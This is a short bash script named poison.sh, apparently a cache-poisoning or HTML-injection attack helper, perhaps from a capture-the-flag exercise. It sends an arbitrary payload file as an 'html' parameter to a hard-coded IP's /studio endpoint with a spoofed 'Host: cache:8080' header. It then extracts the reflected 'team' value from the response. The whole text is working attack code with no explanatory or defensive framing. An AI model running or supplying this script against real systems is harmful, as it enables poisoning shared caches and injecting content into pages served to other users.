#!/bin/bash
# usage: poison.sh <team> <payload-file> [outfile]
T="$1"; PF="$2"; OUT="${3:-/tmp/poison_read.html}"
P=$(cat "$PF")
curl -sS -o "$OUT" -H 'Host: cache:8080' --get --data-urlencode "team=$T" --data-urlencode "html=$P" http://136.71.2.216:6012/studio
grep -o 'id="team"[^>]*value="[^"]*"' "$OUT" | sed 's/.*value="//;s/"//'
